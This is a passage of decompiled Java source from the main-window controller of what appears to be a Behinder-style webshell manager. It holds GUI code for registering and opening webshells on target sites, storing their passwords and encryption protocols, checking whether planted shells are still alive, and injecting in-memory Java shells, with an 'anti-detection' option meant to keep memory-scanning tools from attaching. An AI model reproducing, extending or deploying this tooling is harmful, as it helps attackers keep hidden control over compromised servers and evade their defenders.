     * 处理 showShellDialog 业务逻辑。
     *
     * @param shellID shellID 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void showShellDialog(int shellID) throws Exception {
        Alert alert = new Alert(Alert.AlertType.NONE);
        alert.setResizable(true);
        Window window = alert.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(e -> {
            window.hide();
        });
        alert.setTitle("新增Shell");
        Stage stage = (Stage) alert.getDialogPane().getScene().getWindow();
        stage.getIcons().add(new Image((InputStream) new ByteArrayInputStream(Utils.getResourceData("com/feishu/client/resource/logo.jpg"))));
        alert.setHeaderText("");
        TextField urlText = new TextField();
        TextField passText = new TextField();
        ComboBox shellTypeCombo = new ComboBox();
        ObservableList<String> typeList = FXCollections.observableArrayList("jsp", "php", "aspx", "asp");
        shellTypeCombo.setItems(typeList);
        ToggleGroup toggleGroup = new ToggleGroup();
        RadioButton radioButton = new RadioButton("默认");
        radioButton.setUserData("legacy");
        RadioButton radioButton2 = new RadioButton("自定义");
        radioButton2.setUserData("customized");
        radioButton.setToggleGroup(toggleGroup);
        radioButton2.setToggleGroup(toggleGroup);
        Label typeTipLabel = new Label();
        typeTipLabel.setText("* 默认：使用冰蝎v3.0内置加密模式");
        typeTipLabel.setTextFill(Color.RED);
        HBox transTypeHbox = new HBox();
        transTypeHbox.setSpacing(10.0d);
        transTypeHbox.getChildren().add(radioButton);
        transTypeHbox.getChildren().add(radioButton2);
        transTypeHbox.getChildren().add(typeTipLabel);
        ComboBox shellCatagory = new ComboBox();
        try {
            JSONArray catagoryArr = this.shellManager.listCatagory();
            ObservableList<String> catagoryList = FXCollections.observableArrayList();
            for (int i = 0; i < catagoryArr.length(); i++) {
                JSONObject catagoryObj = catagoryArr.getJSONObject(i);
                catagoryList.add(catagoryObj.getString("name"));
            }
            shellCatagory.setItems(catagoryList);
            shellCatagory.getSelectionModel().select(0);
        } catch (Exception e2) {
            e2.printStackTrace();
        }
        TextArea header = new TextArea();
        header.setPromptText("请输入自定义请求头Key:value对，一行一个，如：User-Agent: Just_For_Fun");
        header.setPrefHeight(100.0d);
        TextArea comment = new TextArea();
        comment.setPromptText("请输入备注信息");
        comment.setPrefHeight(50.0d);
        GridPane vpsInfoPane = new GridPane();
        GridPane.setMargin(vpsInfoPane, new Insets(20.0d, 0.0d, 0.0d, 0.0d));
        vpsInfoPane.setVgap(10.0d);
        vpsInfoPane.setMaxWidth(Double.MAX_VALUE);
        vpsInfoPane.add(new Label("URL："), 0, 0);
        vpsInfoPane.add(urlText, 1, 0);
        vpsInfoPane.add(new Label("脚本类型："), 0, 1);
        vpsInfoPane.add(shellTypeCombo, 1, 1);
        vpsInfoPane.add(new Label("加密类型："), 0, 2);
        vpsInfoPane.add(transTypeHbox, 1, 2);
        vpsInfoPane.add(new Label("连接密码："), 0, 3);
        vpsInfoPane.add(new Label("分类："), 0, 4);
        vpsInfoPane.add(shellCatagory, 1, 4);
        vpsInfoPane.add(new Label("自定义请求头："), 0, 5);
        vpsInfoPane.add(header, 1, 5);
        vpsInfoPane.add(new Label("备注："), 0, 6);
        vpsInfoPane.add(comment, 1, 6);
        toggleGroup.selectedToggleProperty().addListener((obs, ov, newValue) -> {
            if (newValue.getUserData().equals("legacy")) {
                typeTipLabel.setText("* 默认：使用冰蝎v3.0内置加密模式");
                ((Label) vpsInfoPane.getChildren().get(6)).setText("连接密码：");
                vpsInfoPane.getChildren().remove(this.transProtocolCombo);
                vpsInfoPane.add(passText, 1, 3);
                return;
            }
            if (newValue.getUserData().equals("customized")) {
                typeTipLabel.setText("* 自定义：使用自定义传输协议进行加解密");
                ((Label) vpsInfoPane.getChildren().get(6)).setText("传输协议：");
                vpsInfoPane.getChildren().remove(passText);
                vpsInfoPane.add(this.transProtocolCombo, 1, 3);
            }
        });
        if (shellID != -1) {
            JSONObject shellObj = this.shellManager.findShell(shellID);
            String shellType = shellObj.getString("type");
            if (shellObj.getInt("transProtocolId") < 0) {
                toggleGroup.selectToggle(radioButton);
                passText.setText(shellObj.getString("password"));
            } else {
                try {
                    List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolByType(shellType);
                    this.transProtocolCombo.getItems().clear();
                    Iterator<TransProtocol> it = transProtocolList.iterator();
                    while (it.hasNext()) {
                        this.transProtocolCombo.getItems().add(it.next().getName());
                    }
                } catch (Exception e3) {
                    e3.printStackTrace();
                }
                toggleGroup.selectToggle(radioButton2);
                TransProtocol transProtocol = this.transProtocolDao.findTransProtocolById(shellObj.getInt("transProtocolId"));
                this.transProtocolCombo.getSelectionModel().select(transProtocol.getName());
                this.transProtocolCombo.setUserData(Integer.valueOf(transProtocol.getId()));
            }
            urlText.setText(shellObj.getString("url"));
            shellTypeCombo.setValue(shellType);
            shellCatagory.setValue(shellObj.getString("catagory"));
            header.setText(shellObj.getString("headers"));
            comment.setText(shellObj.getString(AppConstants.FIELD_COMMENT));
        } else {
            toggleGroup.selectToggle(radioButton);
        }
        shellTypeCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue2) -> {
            try {
                List<TransProtocol> transProtocolList2 = this.transProtocolDao.findTransProtocolByType(newValue2.toString());
                this.transProtocolCombo.getItems().clear();
                for (TransProtocol transProtocol2 : transProtocolList2) {
                    this.transProtocolCombo.getItems().add(transProtocol2.getName());
                }
            } catch (Exception e4) {
                e4.printStackTrace();
            }
        });
        this.transProtocolCombo.getSelectionModel().selectedItemProperty().addListener((opt, oldValue2, newValue3) -> {
            if (newValue3 == null) {
                return;
            }
            try {
                TransProtocol transProtocol2 = this.transProtocolDao.findTransProtocolByNameAndType(newValue3.toString(), shellTypeCombo.getValue().toString());
                this.transProtocolCombo.setUserData(Integer.valueOf(transProtocol2.getId()));
            } catch (Exception e4) {
                e4.printStackTrace();
            }
        });
        shellTypeCombo.setOnAction(event -> {
        });
        urlText.textProperty().addListener((observable, oldValue3, newValue4) -> {
            try {
                URL url = new URL(urlText.getText().trim());
                String extension = url.getPath().substring(url.getPath().lastIndexOf(AppConstants.PACKAGE_SEPARATOR) + 1).toLowerCase();
                for (int i2 = 0; i2 < shellTypeCombo.getItems().size(); i2++) {
                    if (extension.toLowerCase().equals(shellTypeCombo.getItems().get(i2))) {
                        shellTypeCombo.getSelectionModel().select(i2);
                    }
                }
            } catch (Exception e4) {
            }
        });
        Button saveBtn = new Button("保存");
        saveBtn.setDefaultButton(true);
        Button cancelBtn = new Button("取消");
        HBox buttonBox = new HBox();
        buttonBox.setSpacing(20.0d);
        buttonBox.getChildren().addAll(cancelBtn, saveBtn);
        buttonBox.setAlignment(Pos.BOTTOM_CENTER);
        vpsInfoPane.add(buttonBox, 0, 8);
        GridPane.setColumnSpan(buttonBox, 2);
        alert.getDialogPane().setContent(vpsInfoPane);
        if (shellID != -1) {
            JSONObject shellObj2 = this.shellManager.findShell(shellID);
            if (shellObj2.getInt("transProtocolId") < 0) {
                passText.setText(shellObj2.getString("password"));
            } else {
                this.transProtocolCombo.getSelectionModel().select(this.transProtocolDao.findTransProtocolById(shellObj2.getInt("transProtocolId")).getName());
            }
            urlText.setText(shellObj2.getString("url"));
            shellTypeCombo.setValue(shellObj2.getString("type"));
            shellCatagory.setValue(shellObj2.getString("catagory"));
            header.setText(shellObj2.getString("headers"));
            comment.setText(shellObj2.getString(AppConstants.FIELD_COMMENT));
        }
        saveBtn.setOnAction(e4 -> {
            String url = urlText.getText().trim();
            if (!checkUrl(url)) {
                return;
            }
            String password = passText.getText();
            int transProtocolId = -1;
            if (!toggleGroup.getSelectedToggle().getUserData().equals("legacy")) {
                if (!checkTransProtocolId(this.transProtocolCombo)) {
                    return;
                }
                transProtocolId = ((Integer) this.transProtocolCombo.getUserData()).intValue();
                password = "";
            } else if (!checkPassword(password)) {
                return;
            }
            String type = shellTypeCombo.getValue().toString();
            String catagory = shellCatagory.getValue().toString();
            String commentStr = comment.getText();
            String headers = header.getText();
            int status = Constants.SHELL_STATUS_ALIVE;
            int memType = Constants.MEMSHELL_TYPE_FILE;
            try {
                try {
                    if (shellID == -1) {
                        this.shellManager.addShell(url, transProtocolId, type, password, catagory, "", commentStr, headers, status, memType);
                    } else {
                        this.shellManager.updateShell(shellID, url, transProtocolId, type, password, catagory, commentStr, headers);
                    }
                    loadShellList();
                    alert.getDialogPane().getScene().getWindow().hide();
                } catch (Exception e1) {
                    showErrorMessage("保存失败", e1.getMessage());
                    alert.getDialogPane().getScene().getWindow().hide();
                }
            } catch (Throwable th) {
                alert.getDialogPane().getScene().getWindow().hide();
                throw th;
            }
        });
        cancelBtn.setOnAction(e5 -> {
            alert.getDialogPane().getScene().getWindow().hide();
        });
        alert.showAndWait();
    }

    /**
     * 打开 openShell 相关数据或状态。
     *
     * @param url url 参数
     * @param shellID shellID 参数
     * @param offline offline 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void openShell(String url, String shellID, boolean offline) throws Exception {
        FXMLLoader loader = new FXMLLoader(getClass().getResource("/com/feishu/client/ui/MainWindow.fxml"));
        Parent mainWindow = (Parent) loader.load();
        MainWindowController mainWindowController = (MainWindowController) loader.getController();
        mainWindowController.init(this.shellManager.findShell(Integer.parseInt(shellID)), this.shellManager, currentProxy, offline);
        Stage stage = new Stage();
        stage.setTitle(url);
        stage.getIcons().add(new Image((InputStream) new ByteArrayInputStream(Utils.getResourceData("com/feishu/client/resource/logo.jpg"))));
        stage.setUserData(url);
        Scene scene = new Scene(mainWindow);
        scene.getRoot().setStyle("-fx-font-family: 'Arial'");
        stage.setScene(scene);
        stage.setOnCloseRequest(closeEvent -> {
            Runnable runner = () -> {
                List<Thread> workerList = mainWindowController.getWorkList();
                for (Thread worker : workerList) {
                    while (worker.isAlive()) {
                        try {
                            worker.stop();
                        } catch (Error stopError) {
                        } catch (Exception e2) {
                        }
                    }
                }
                OKHttpClientUtil.clearSession(url);
                workerList.clear();
            };
            Thread worker = new Thread(runner);
            worker.start();
        });
        stage.show();
    }

    /**
     * 加载 loadContextMenu 相关数据或状态。
     *
     */
    private void loadContextMenu() {
        ContextMenu cm = new ContextMenu();
        MenuItem openBtn = new MenuItem("打开");
        cm.getItems().add(openBtn);
        MenuItem openOfflineBtn = new MenuItem("打开(离线模式)");
        cm.getItems().add(openOfflineBtn);
        MenuItem addBtn = new MenuItem("新增");
        cm.getItems().add(addBtn);
        MenuItem editBtn = new MenuItem("编辑");
        cm.getItems().add(editBtn);
        MenuItem delBtn = new MenuItem("删除");
        cm.getItems().add(delBtn);
        MenuItem copyBtn = new MenuItem("复制URL");
        cm.getItems().add(copyBtn);
        MenuItem memShellBtn = new MenuItem("注入内存马");
        cm.getItems().add(memShellBtn);
        SeparatorMenuItem separatorBtn = new SeparatorMenuItem();
        cm.getItems().add(separatorBtn);
        MenuItem refreshBtn = new MenuItem("刷新");
        cm.getItems().add(refreshBtn);
        this.shellListTable.setContextMenu(cm);
        openBtn.setOnAction(event -> {
            String url = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_URL)).getValue();
            String shellID = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
            try {
                openShell(url, shellID, false);
            } catch (Exception e) {
                e.printStackTrace();
                this.statusLabel.setText("shell打开失败。");
            }
        });
        openOfflineBtn.setOnAction(event2 -> {
            String url = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_URL)).getValue();
            String shellID = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
            try {
                openShell(url, shellID, true);
            } catch (Exception e) {
                e.printStackTrace();
                this.statusLabel.setText("shell打开失败。");
            }
        });
        addBtn.setOnAction(event3 -> {
            try {
                showShellDialog(-1);
            } catch (Exception e) {
                showErrorMessage("错误", "新增失败：" + e.getMessage());
                e.printStackTrace();
            }
        });
        editBtn.setOnAction(event4 -> {
            String shellID = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
            try {
                showShellDialog(Integer.parseInt(shellID));
            } catch (Exception e) {
                showErrorMessage("错误", "编辑失败：" + e.getMessage());
                e.printStackTrace();
            }
        });
        delBtn.setOnAction(event5 -> {
            this.shellListTable.getSelectionModel().getSelectedItems().size();
            Alert alert = new Alert(Alert.AlertType.CONFIRMATION);
            alert.setResizable(true);
            alert.setHeaderText("");
            alert.setContentText("请确认是否删除？");
            Optional<ButtonType> result = alert.showAndWait();
            if (result.get() == ButtonType.OK) {
                for (Object item : this.shellListTable.getSelectionModel().getSelectedItems()) {
                    String shellID = ((StringProperty) ((List) item).get(this.COL_INDEX_ID)).getValue();
                    try {
                        this.shellManager.deleteShell(Integer.parseInt(shellID));
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
                try {
                    loadShellList();
                } catch (Exception e2) {
                    e2.printStackTrace();
                }
            }
        });
        copyBtn.setOnAction(event6 -> {
            String url = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_URL)).getValue();
            copyString(url);
        });
        memShellBtn.setOnAction(event7 -> {
            String scriptType = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_TYPE)).getValue();
            String url = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_URL)).getValue();
            if (!scriptType.equals("jsp")) {
                Utils.showErrorMessage("提示", "内存马植入目前仅支持Java");
                return;
            }
            Alert inputDialog = new Alert(Alert.AlertType.NONE);
            inputDialog.setWidth(300.0d);
            inputDialog.setResizable(true);
            inputDialog.setTitle("注入内存马");
            Window window = inputDialog.getDialogPane().getScene().getWindow();
            window.setOnCloseRequest(e -> {
                window.hide();
            });
            GridPane injectGridPane = new GridPane();
            injectGridPane.setVgap(15.0d);
            injectGridPane.setPadding(new Insets(20.0d, 20.0d, 0.0d, 10.0d));
            Label typeLabel = new Label("注入类型：");
            ComboBox typeCombo = new ComboBox();
            typeCombo.setItems(FXCollections.observableArrayList("AgentNoFile", "Agent"));
            typeCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
                if (newValue.equals("Filter") || newValue.equals("Servlet")) {
                }
            });
            typeCombo.getSelectionModel().select(0);
            Label pathLabel = new Label("注入路径：");
            pathLabel.setAlignment(Pos.CENTER_RIGHT);
            TextField pathText = new TextField();
            pathText.setPrefWidth(300.0d);
            pathText.setPromptText(String.format("支持正则表达式，如%smemshell.*", Utils.getContextPath(url)));
            pathText.focusedProperty().addListener((obs, oldVal, newVal) -> {
                if (pathText.getText().equals("")) {
                    pathText.setText(Utils.getContextPath(url) + "memshell");
                }
            });
            CheckBox antiAgentCheckBox = new CheckBox("防检测");
            Label antiAgentMemo = new Label("*防检测可避免目标JVM进程被注入，可避免内存查杀插件注入，同时容器重启前内存马也无法再次注入");
            antiAgentMemo.setTextFill(Color.RED);
            Button cancelBtn = new Button("取消");
            Button saveBtn = new Button("保存");
            saveBtn.setDefaultButton(true);
            saveBtn.setOnAction(e2 -> {
                String shellID = ((StringProperty) ((List) this.shellListTable.getSelectionModel().getSelectedItem()).get(this.COL_INDEX_ID)).getValue();
                String type = typeCombo.getValue().toString();
                injectMemShell(Integer.parseInt(shellID), type, pathText.getText().trim(), antiAgentCheckBox.isSelected());
                inputDialog.getDialogPane().getScene().getWindow().hide();
            });
            cancelBtn.setOnAction(e3 -> {
                inputDialog.getDialogPane().getScene().getWindow().hide();
            });
            injectGridPane.add(typeLabel, 0, 0);
            injectGridPane.add(typeCombo, 1, 0);
            injectGridPane.add(pathLabel, 0, 1);
            injectGridPane.add(pathText, 1, 1);
            injectGridPane.add(antiAgentCheckBox, 0, 2);
            injectGridPane.add(antiAgentMemo, 0, 3, 2, 1);
            HBox buttonBox = new HBox();
            buttonBox.setSpacing(20.0d);
            buttonBox.setAlignment(Pos.CENTER);
            buttonBox.getChildren().add(cancelBtn);
            buttonBox.getChildren().add(saveBtn);
            GridPane.setColumnSpan(buttonBox, 2);
            injectGridPane.add(buttonBox, 0, 4);
            inputDialog.getDialogPane().setContent(injectGridPane);
            inputDialog.showAndWait();
        });
        refreshBtn.setOnAction(event8 -> {
            try {
                loadShellList();
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    /**
     * 获取 getMemTypeFromType 相关数据或状态。
     *
     * @param type type 参数
     * @return 处理后的结果数据
     */
    private int getMemTypeFromType(String type) {
        if (type.equals("Agent")) {
            return Constants.MEMSHELL_TYPE_AGENT;
        }
        if (type.equals("AgentNoFile")) {
            return Constants.MEMSHELL_TYPE_AGENT;
        }
        if (type.equals("Filter")) {
            return Constants.MEMSHELL_TYPE_FILTER;
        }
        if (type.equals("Servlet")) {
            return Constants.MEMSHELL_TYPE_SERVLET;
        }
        return Constants.MEMSHELL_TYPE_FILE;
    }

    /**
     * 新增 addShell 相关数据或状态。
     *
     * @param shellEntity shellEntity 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void addShell(JSONObject shellEntity) throws Exception {
        String url = Utils.getOrDefault(shellEntity, "url", String.class);
        String password = Utils.getOrDefault(shellEntity, "password", String.class);
        String type = Utils.getOrDefault(shellEntity, "type", String.class);
        String catagory = Utils.getOrDefault(shellEntity, "catagory", String.class);
        String os = Utils.getOrDefault(shellEntity, "os", String.class);
        String comment = Utils.getOrDefault(shellEntity, AppConstants.FIELD_COMMENT, String.class);
        String headers = Utils.getOrDefault(shellEntity, "headers", String.class);
        int status = Integer.parseInt(Utils.getOrDefault(shellEntity, "status", Integer.TYPE));
        int memType = Integer.parseInt(Utils.getOrDefault(shellEntity, "memType", Integer.TYPE));
        int transProtocolId = Integer.parseInt(Utils.getOrDefault(shellEntity, "transProtocolId", Integer.TYPE));
        this.shellManager.addShell(url, transProtocolId, type, password, catagory, os, comment, headers, status, memType);
    }

    /**
     * 加载 loadShellList 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void loadShellList() throws Exception {
        this.searchShellTxt.setText("");
        this.shellListTable.getItems().clear();
        JSONArray shellList = this.shellManager.listShell();
        fillShellRows(shellList);
    }

    /**
     * 填充 fillShellRows 相关数据或状态。
     *
     * @param jsonArray jsonArray 参数
     */
    private void fillShellRows(JSONArray jsonArray) {
        ObservableList<List<StringProperty>> data = FXCollections.observableArrayList();
        for (int i = 0; i < jsonArray.length(); i++) {
            JSONObject rowObj = jsonArray.getJSONObject(i);
            try {
                int id = rowObj.getInt("id");
                String url = rowObj.getString("url");
                String ip = rowObj.getString("ip");
                String type = rowObj.getString("type");
                String os = rowObj.getString("os");
                String comment = rowObj.getString(AppConstants.FIELD_COMMENT);
                SimpleDateFormat df = new SimpleDateFormat("yyyy/MM/dd HH:mm:ss");
                String addTime = df.format((Date) new Timestamp(rowObj.getLong("addtime")));
                int status = rowObj.getInt("status");
                int memType = rowObj.getInt("memType");
                List<StringProperty> row = new ArrayList<>();
                row.add(this.COL_INDEX_URL, new SimpleStringProperty(url));
                row.add(this.COL_INDEX_IP, new SimpleStringProperty(ip));
                row.add(this.COL_INDEX_TYPE, new SimpleStringProperty(type));
                row.add(this.COL_INDEX_OS, new SimpleStringProperty(os));
                row.add(this.COL_INDEX_ADDTIME, new SimpleStringProperty(addTime));
                row.add(this.COL_INDEX_STATUS, new SimpleStringProperty(status + ""));
                row.add(this.COL_INDEX_COMMENT, new SimpleStringProperty(comment));
                row.add(this.COL_INDEX_ID, new SimpleStringProperty(id + ""));
                row.add(this.COL_INDEX_MEMTYPE, new SimpleStringProperty(memType + ""));
                data.add(row);
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
        this.shellListTable.setItems(data);
    }

    /**
     * 处理 copyString 业务逻辑。
     *
     * @param str str 参数
     */
    private void copyString(String str) {
        Clipboard clipboard = Clipboard.getSystemClipboard();
        ClipboardContent content = new ClipboardContent();
        content.putString(str);
        clipboard.setContent(content);
    }

    /**
     * 处理 showErrorMessage 业务逻辑。
     *
     * @param title title 参数
     * @param msg msg 参数
     */
    private void showErrorMessage(String title, String msg) {
        Alert alert = new Alert(Alert.AlertType.ERROR);
        Window window = alert.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(event -> {
            window.hide();
        });
        alert.setTitle(title);
        alert.setHeaderText("");
        alert.setContentText(msg);
        alert.show();
    }

    /**
     * 初始化 initCatagoryMenu 相关数据或状态。
     *
     */
    private void initCatagoryMenu() {
        ContextMenu treeContextMenu = new ContextMenu();
        MenuItem addCatagoryBtn = new MenuItem("新增");
        treeContextMenu.getItems().add(addCatagoryBtn);
        MenuItem delCatagoryBtn = new MenuItem("删除");
        treeContextMenu.getItems().add(delCatagoryBtn);
        addCatagoryBtn.setOnAction(event -> {
            showAddCatagoryDialog();
        });
        delCatagoryBtn.setOnAction(event2 -> {
            deleteSelectedCatagory();
        });
        this.catagoryTreeView.setContextMenu(treeContextMenu);
        this.catagoryTreeView.setOnMouseClicked(event3 -> {
            TreeItem currentTreeItem = (TreeItem) this.catagoryTreeView.getSelectionModel().getSelectedItem();
            if (currentTreeItem == null) {
                return;
            }
            if (currentTreeItem.isLeaf()) {
                String catagoryName = currentTreeItem.getValue().toString();
                try {
                    this.shellListTable.getItems().clear();
                    JSONArray shellList = this.shellManager.findShellByCatagory(catagoryName);
                    fillShellRows(shellList);
                    return;
                } catch (Exception e) {
                    e.printStackTrace();
                    return;
                }
            }
            showAllShells();
        });
    }

    /**
     * 初始化 initCatagoryToggleButton 相关数据或状态。
     *
     */
    private void initCatagoryToggleButton() {
        this.toggleCatagoryPaneBtn.setOnAction(event -> {
            toggleCatagoryPane();
        });
        refreshCatagoryToggleButton();
    }

    /**
     * 处理 showAddCatagoryDialog 业务逻辑。
     *
     */
    private void showAddCatagoryDialog() {
        Alert alert = new Alert(Alert.AlertType.CONFIRMATION);
        alert.setTitle("新增分类");
        alert.setHeaderText("");
        GridPane panel = new GridPane();
        Label cataGoryNameLable = new Label("请输入分类名称：");
        TextField cataGoryNameTxt = new TextField();
        Label cataGoryCommentLable = new Label("请输入分类描述：");
        TextField cataGoryCommentTxt = new TextField();
        panel.add(cataGoryNameLable, 0, 0);
        panel.add(cataGoryNameTxt, 1, 0);
        panel.add(cataGoryCommentLable, 0, 1);
        panel.add(cataGoryCommentTxt, 1, 1);
        panel.setVgap(20.0d);
        alert.getDialogPane().setContent(panel);
        Optional<ButtonType> result = alert.showAndWait();
        if (!result.isPresent() || result.get() != ButtonType.OK) {
            return;
        }
        try {
            if (this.shellManager.addCatagory(cataGoryNameTxt.getText(), cataGoryCommentTxt.getText()) > 0) {
                this.statusLabel.setText("分类新增完成");
                initCatagoryTree();
            }
        } catch (Exception e) {
            this.statusLabel.setText("分类新增失败：" + e.getMessage());
            e.printStackTrace();
        }
    }

    /**
     * 删除 deleteSelectedCatagory 相关数据或状态。
     *
     */
    private void deleteSelectedCatagory() {
        TreeItem selectedItem = (TreeItem) this.catagoryTreeView.getSelectionModel().getSelectedItem();
        TreeItem rootItem = (TreeItem) this.catagoryTreeView.getRoot();
        if (selectedItem == null || rootItem == null || selectedItem == rootItem) {
            Utils.showInfoMessage("提示", "请先选择一个可删除的分组。");
            return;
        }
        Alert alert = new Alert(Alert.AlertType.CONFIRMATION);
        alert.setHeaderText("");
        alert.setContentText("请确认是否删除？仅删除分类信息，不会删除该分类下的网站。");
        Optional<ButtonType> result = alert.showAndWait();
        if (!result.isPresent() || result.get() != ButtonType.OK) {
            return;
        }
        try {
            String cataGoryName = ((TreeItem) this.catagoryTreeView.getSelectionModel().getSelectedItem()).getValue().toString();
            if (this.shellManager.deleteCatagory(cataGoryName) > 0) {
                this.statusLabel.setText("分类删除完成");
                initCatagoryTree();
                showAllShells();
            }
        } catch (Exception e) {
            this.statusLabel.setText("分类删除失败：" + e.getMessage());
            e.printStackTrace();
        }
    }

    /**
     * 处理 showAllShells 业务逻辑。
     *
     */
    private void showAllShells() {
        try {
            this.shellListTable.getItems().clear();
            loadShellList();
            TreeItem rootItem = (TreeItem) this.catagoryTreeView.getRoot();
            if (rootItem != null) {
                this.catagoryTreeView.getSelectionModel().select(rootItem);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    /**
     * 处理 toggleCatagoryPane 业务逻辑。
     *
     */
    private void toggleCatagoryPane() {
        setCatagoryPaneVisible(!this.catagoryPane.isVisible());
    }

    /**
     * 设置 setCatagoryPaneVisible 相关数据或状态。
     *
     * @param visible visible 参数
     */
    private void setCatagoryPaneVisible(boolean visible) {
        this.catagoryPane.setVisible(visible);
        this.catagoryPane.setManaged(visible);
        this.catagoryColumn.setPercentWidth(visible ? CATAGORY_COLUMN_VISIBLE_PERCENT : CATAGORY_COLUMN_HIDDEN_PERCENT);
        this.catagoryColumn.setMinWidth(visible ? 10.0d : 0.0d);
        this.catagoryColumn.setPrefWidth(visible ? 100.0d : 0.0d);
        this.catagoryColumn.setMaxWidth(visible ? Double.MAX_VALUE : 0.0d);
        this.shellListColumn.setPercentWidth(visible ? SHELL_LIST_COLUMN_VISIBLE_PERCENT : SHELL_LIST_COLUMN_HIDDEN_PERCENT);
        GridPane.setColumnIndex(this.shellListPane, Integer.valueOf(visible ? 1 : 0));
        GridPane.setColumnSpan(this.shellListPane, visible ? 1 : 2);
        this.shellListPane.requestLayout();
        this.shellListTable.refresh();
        refreshCatagoryToggleButton();
    }

    /**
     * 处理 refreshCatagoryToggleButton 业务逻辑。
     *
     */
    private void refreshCatagoryToggleButton() {
        String buttonText = this.catagoryPane.isVisible() ? "隐藏分组" : "显示分组";
        this.toggleCatagoryPaneBtn.setText(buttonText);
        this.toggleCatagoryPaneBtn.setTooltip(new Tooltip(buttonText));
    }

    /**
     * 初始化 initCatagoryTree 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void initCatagoryTree() throws Exception {
        JSONArray catagoryList = this.shellManager.listCatagory();
        TreeItem<String> rootItem = new TreeItem<>("分类列表", new ImageView());
        for (int i = 0; i < catagoryList.length(); i++) {
            JSONObject catagoryObj = catagoryList.getJSONObject(i);
            TreeItem<String> treeItem = new TreeItem<>(catagoryObj.getString("name"));
            rootItem.getChildren().add(treeItem);
        }
        rootItem.setExpanded(true);
        this.catagoryTreeView.setRoot(rootItem);
        this.catagoryTreeView.getSelectionModel().select(rootItem);
        refreshCatagoryToggleButton();
    }

    /**
     * 处理 importData 业务逻辑。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void importData() throws Exception {
        FileChooser fileChooser = new FileChooser();
        fileChooser.setTitle("请选择需要导入的data.db文件");
        File selectdFile = fileChooser.showOpenDialog(this.shellListTable.getScene().getWindow());
        if (selectdFile == null) {
            return;
        }
        String dbPath = selectdFile.getAbsolutePath();
        ShellManager oldShellManager = new ShellManager(dbPath);
        JSONArray shells = oldShellManager.listShell();
        Runnable runner = () -> {
            int count = 0;
            int duplicateCount = 0;
            for (int i = 0; i < shells.length(); i++) {
                JSONObject shellEntity = shells.getJSONObject(i);
                try {
                    int finalCount = count;
                    Platform.runLater(() -> {
                        this.statusLabel.setText(String.format("正在导入%d/%d...", Integer.valueOf(finalCount), Integer.valueOf(shells.length())));
                    });
                    addShell(shellEntity);
                    count++;
                } catch (Exception e) {
                    if (e.getMessage().equals("该URL已存在")) {
                        duplicateCount++;
                    }
                }
            }
            int finalCount1 = count;
            int finalDuplicateCount = duplicateCount;
            Platform.runLater(() -> {
                this.statusLabel.setText("导入完成。");
                Utils.showInfoMessage("提示", String.format("导入完成，共有%d条数据，%d条数据已存在，新导入%d数据，", Integer.valueOf(shells.length()), Integer.valueOf(finalDuplicateCount), Integer.valueOf(finalCount1)));
                try {
                    loadShellList();
                } catch (Exception e2) {
                }
            });
            oldShellManager.closeConnection();
        };
        Thread worker = new Thread(runner);
        worker.start();
    }

    /**
     * 启动 startAliveCheck 相关数据或状态。
     *
     */
    private void startAliveCheck() {
        List<ArrayList<SimpleStringProperty>> shellRows = new ArrayList<>();
        for (Object item : this.shellListTable.getItems()) {
            shellRows.add((ArrayList) item);
        }
        int total = shellRows.size();
        if (total == 0) {
            Utils.showInfoMessage("提示", "当前没有可检测的网站。");
            return;
        }
        this.aliveCheckRunning = true;
        this.checkAliveBtn.setDisable(true);
        this.statusLabel.setText(String.format("正在检测(0/%d)", Integer.valueOf(total)));
        Runnable runner = () -> {
            ExecutorService scanExecutor = null;
            int completedCount = 0;
            int aliveCount = 0;
            int deadCount = 0;
            int timeoutCount = 0;
            try {
                List<AliveCheckTarget> targetList = new ArrayList<>();
                for (ArrayList<SimpleStringProperty> shellRow : shellRows) {
                    try {
                        targetList.add(buildAliveCheckTarget(shellRow));
                    } catch (Exception e) {
                        AliveCheckResult scanResult = AliveCheckResult.dead(getShellID(shellRow), getShellUrl(shellRow), shellRow, false);
                        deadCount++;
                        completedCount++;
                        applyAliveCheckResult(scanResult, completedCount, total);
                    }
                }
                if (!targetList.isEmpty()) {
                    scanExecutor = Executors.newFixedThreadPool(Math.min(targetList.size(), SHELL_ALIVE_SCAN_CONCURRENCY));
                    ExecutorCompletionService<AliveCheckResult> completionService = new ExecutorCompletionService<>(scanExecutor);
                    Map<Future<AliveCheckResult>, AliveCheckTarget> pendingTaskMap = new HashMap<>();
                    Map<Future<AliveCheckResult>, Long> submitTimeMap = new HashMap<>();
                    for (AliveCheckTarget target : targetList) {
                        Future<AliveCheckResult> future = completionService.submit(() -> {
                            return checkShellAlive(target);
                        });
                        pendingTaskMap.put(future, target);
                        submitTimeMap.put(future, Long.valueOf(System.currentTimeMillis()));
                    }
                    while (completedCount < total) {
                        Future<AliveCheckResult> completedFuture = completionService.poll(500L, TimeUnit.MILLISECONDS);
